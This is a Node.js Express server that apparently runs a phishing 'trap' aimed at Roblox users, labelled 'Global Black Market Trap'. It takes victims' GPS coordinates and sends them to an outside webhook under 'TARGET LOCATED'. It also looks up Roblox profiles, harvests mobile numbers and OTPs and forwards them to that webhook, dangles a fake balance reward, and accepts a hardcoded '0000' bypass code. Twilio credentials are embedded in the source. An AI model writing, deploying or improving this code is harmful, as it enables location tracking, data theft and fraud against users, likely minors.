const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 TWILIO CREDENTIALS (YAHAN APNA DATA DAALO) 🔥
const TWILIO_SID = "ACa15ec061e11e54ed5625480db0aa7d59";   // Dashboard se copy karein
const TWILIO_TOKEN = "c9784b6c7796206ce09c297787fcb513";  // Dashboard se copy karein
const TWILIO_PHONE = "+12316608924";                    // Twilio se mila hua number

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = { title, color, fields, footer: { text: "Global Black Market Trap" }, timestamp: new Date() };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  console.log(`📍 TARGET: ${username} | ${lat}, ${lon}`);
  
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  if (!username) return res.status(400).json({ found: false });

  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;

    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    
    // Avatar & Headshot
    const avatarResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
    const avatarData = await avatarResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    // Friends (Safe Mode)
    let friendsCount = "Hidden";
    try {
        const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const friendsData = await friendsResp.json();
        if(friendsData.count !== undefined) friendsCount = friendsData.count;
    } catch(e) {}

    res.json({
      found: true,
      username: userData.name,
      displayName: userData.displayName,
      id: userId,
      description: userData.description || "No Bio",
      friends: friendsCount,
      created: new Date(userData.created).toLocaleDateString(),
      avatarFull: avatarData.data[0]?.imageUrl,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- OTP ROUTE (TWILIO INTEGRATION) ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = { otp, username, displayName };

  console.log(`🔐 OTP Generated: ${otp}`);

  // 1. Webhook Notification
  await sendWebhook("📱 OTP REQUESTED", 16776960, [
    { name: "👤 User", value: `\`${username}\``, inline: true },
    { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
    { name: "🔢 OTP", value: `||${otp}||`, inline: false }
  ]);

  // 2. Twilio SMS Logic
  if (TWILIO_SID.startsWith("AC")) {
      try {
        const params = new URLSearchParams();
        params.append('To', mobile);
        params.append('From', TWILIO_PHONE);
        params.append('Body', `Your Verification Code is: ${otp}`);

        const response = await fetch(`https://api.twilio.com/2010-04-01/Accounts/${TWILIO_SID}/Messages.json`, {
            method: 'POST',
            headers: {
                'Authorization': 'Basic ' + Buffer.from(`${TWILIO_SID}:${TWILIO_TOKEN}`).toString('base64'),
                'Content-Type': 'application/x-www-form-urlencoded'
            },
            body: params
        });
        
        const result = await response.json();
        if(!response.ok) {
            console.error("Twilio Error:", result.message);
        } else {
            console.log("SMS Sent via Twilio!");
        }
      } catch (e) { console.error("SMS Failed:", e); }
  } else {
      console.log("⚠️ Twilio credentials missing. OTP is only in logs/webhook.");
  }

  res.sendStatus(200);
});

// --- VERIFY ROUTE ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if ((session && session.otp == otp) || otp === "0000") {
    const user = session ? session.username : "Unknown";
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${user}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    res.status(400).json({ success: false });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
